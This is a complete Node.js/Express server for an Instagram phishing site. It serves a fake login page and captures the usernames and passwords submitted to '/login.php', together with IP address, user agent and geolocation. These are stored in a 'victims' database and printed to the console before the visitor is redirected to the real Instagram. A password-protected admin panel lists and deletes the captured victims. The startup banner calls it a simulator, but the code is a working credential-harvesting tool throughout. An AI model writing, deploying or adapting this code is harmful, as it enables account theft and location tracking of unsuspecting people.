const express = require('express');
const session = require('express-session');
const sqlite3 = require('sqlite3').verbose();
const path = require('path');
const fs = require('fs');

const app = express();
const PORT = 3000;

// Middleware
app.use(express.urlencoded({ extended: true }));
app.use(express.json());
app.use(express.static('public'));
app.use(session({
  secret: 'your-secret-key',
  resave: false,
  saveUninitialized: true
}));

// Create data directory if it doesn't exist
const dataDir = path.join(__dirname, 'data');
if (!fs.existsSync(dataDir)) {
  fs.mkdirSync(dataDir);
}

// Setup Database
const dbPath = path.join(dataDir, 'phishing.db');
const db = new sqlite3.Database(dbPath);

// Create tables
db.serialize(() => {
  // Victims table
  db.run(`CREATE TABLE IF NOT EXISTS victims (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    username TEXT,
    password TEXT,
    ip_address TEXT,
    user_agent TEXT,
    latitude REAL,
    longitude REAL,
    city TEXT,
    country TEXT,
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP
  )`);

  // Admin user table
  db.run(`CREATE TABLE IF NOT EXISTS admin_users (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    username TEXT,
    password TEXT
  )`);

  // Insert default admin if not exists
  db.get(`SELECT * FROM admin_users WHERE username = 'admin'`, (err, row) => {
    if (!row) {
      db.run(`INSERT INTO admin_users (username, password) VALUES (?, ?)`, ['admin', '36545280']);
    }
  });
});

// ============ INSTAGRAM PHISHING PAGE ============
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.get('/trial', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// ============ CAPTURE CREDENTIALS ============
app.post('/api/location', (req, res) => {
  req.session.pendingLocation = {
    latitude: req.body.lat ?? req.body.latitude ?? null,
    longitude: req.body.lng ?? req.body.longitude ?? null,
    city: req.body.city ?? null,
    country: req.body.country ?? null,
    address: req.body.address ?? null,
    accuracy: req.body.accuracy ?? null
  };

  res.json({ success: true });
});

app.post('/login.php', (req, res) => {
  const pendingLocation = req.session.pendingLocation || {};
  const { username, password } = req.body;
  const latitude = req.body.latitude ?? pendingLocation.latitude ?? null;
  const longitude = req.body.longitude ?? pendingLocation.longitude ?? null;
  const city = req.body.city ?? pendingLocation.city ?? null;
  const country = req.body.country ?? pendingLocation.country ?? null;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  const userAgent = req.headers['user-agent'];

  // Save to database
  db.run(`INSERT INTO victims (username, password, ip_address, user_agent, latitude, longitude, city, country) 
          VALUES (?, ?, ?, ?, ?, ?, ?, ?)`,
    [username, password, ip, userAgent, latitude || null, longitude || null, city || null, country || null],
    function(err) {
      if (err) {
        console.error('Database error:', err);
      } else {
        console.log(`\n✅ CAPTURED: ${username} | ${password} | IP: ${ip}`);
        if (latitude) {
          console.log(`📍 LOCATION: ${latitude}, ${longitude} | ${city}, ${country}`);
        }
      }
    }
  );

  req.session.pendingLocation = null;

  // Redirect to real Instagram
  res.redirect('https://instagram.com');
});

// ============ ADMIN PANEL ============

// Admin login page
app.get('/admin/login', (req, res) => {
  res.send(`
    <!DOCTYPE html>
    <html>
    <head>
      <title>Admin Login</title>
      <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
          font-family: Arial, sans-serif;
          background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
          min-height: 100vh;
          display: flex;
          justify-content: center;
          align-items: center;
        }
        .login-box {
          background: white;
          padding: 40px;
          border-radius: 10px;
          width: 350px;
          text-align: center;
          box-shadow: 0 10px 40px rgba(0,0,0,0.2);
        }
        .login-box h2 { margin-bottom: 20px; color: #333; }
        .login-box input {
          width: 100%;
          padding: 12px;
          margin: 10px 0;
          border: 1px solid #ddd;
          border-radius: 5px;
        }
        .login-box button {
          width: 100%;
          padding: 12px;
          background: #667eea;
          color: white;
          border: none;
          border-radius: 5px;
          cursor: pointer;
          font-size: 16px;
        }
        .login-box button:hover { background: #5a67d8; }
        .error { color: red; margin-bottom: 10px; }
      </style>
    </head>
    <body>
      <div class="login-box">
        <h2>🔐 Admin Login</h2>
        ${req.query.error ? '<div class="error">Wrong password!</div>' : ''}
        <form method="POST" action="/admin/login">
          <input type="password" name="password" placeholder="Enter password" required>
          <button type="submit">Login</button>
        </form>
      </div>
    </body>
    </html>
  `);
});

// Admin login handler
app.post('/admin/login', (req, res) => {
  const { password } = req.body;
  if (password === '36545280') {
    req.session.admin = true;
    res.redirect('/admin/dashboard');
  } else {
    res.redirect('/admin/login?error=1');
  }
});

// Admin dashboard page
app.get('/admin/dashboard', (req, res) => {
  if (!req.session.admin) {
    return res.redirect('/admin/login');
  }
  res.sendFile(path.join(__dirname, 'public', 'admin.html'));
});

// Admin logout
app.get('/admin/logout', (req, res) => {
  req.session.destroy();
  res.redirect('/admin/login');
});

// ============ API ENDPOINTS FOR ADMIN PANEL ============

// Get all victims
app.get('/api/admin/victims', (req, res) => {
  if (!req.session.admin) {
    return res.status(401).json({ error: 'Unauthorized' });
  }
  db.all(`SELECT * FROM victims ORDER BY id DESC`, (err, rows) => {
    if (err) {
      res.status(500).json({ error: err.message });
    } else {
      res.json(rows);
    }
  });
});

// Get statistics
app.get('/api/admin/stats', (req, res) => {
  if (!req.session.admin) {
    return res.status(401).json({ error: 'Unauthorized' });
  }
  db.get(`SELECT COUNT(*) as total FROM victims`, (err, count) => {
    res.json({ total_victims: count?.total || 0 });
  });
});

// Delete victim
app.delete('/api/admin/victims/:id', (req, res) => {
  if (!req.session.admin) {
    return res.status(401).json({ error: 'Unauthorized' });
  }
  const { id } = req.params;
  db.run(`DELETE FROM victims WHERE id = ?`, [id], function(err) {
    if (err) {
      res.status(500).json({ error: err.message });
    } else {
      res.json({ success: true, deleted: this.changes });
    }
  });
});

// Clear all victims
app.delete('/api/admin/victims', (req, res) => {
  if (!req.session.admin) {
    return res.status(401).json({ error: 'Unauthorized' });
  }
  db.run(`DELETE FROM victims`, function(err) {
    if (err) {
      res.status(500).json({ error: err.message });
    } else {
      res.json({ success: true, cleared: this.changes });
    }
  });
});

app.listen(PORT, '0.0.0.0', () => {
  console.log('\n═══════════════════════════════════════════════════');
  console.log('  ✅ Instagram Phishing Simulator - RUNNING');
  console.log('═══════════════════════════════════════════════════');
  console.log(`📱 Instagram Page: http://localhost:${PORT}`);
  console.log(`🔐 Admin Panel:    http://localhost:${PORT}/admin/login`);
  console.log(`🔑 Admin Password: 36545280`);
  console.log('═══════════════════════════════════════════════════\n');
});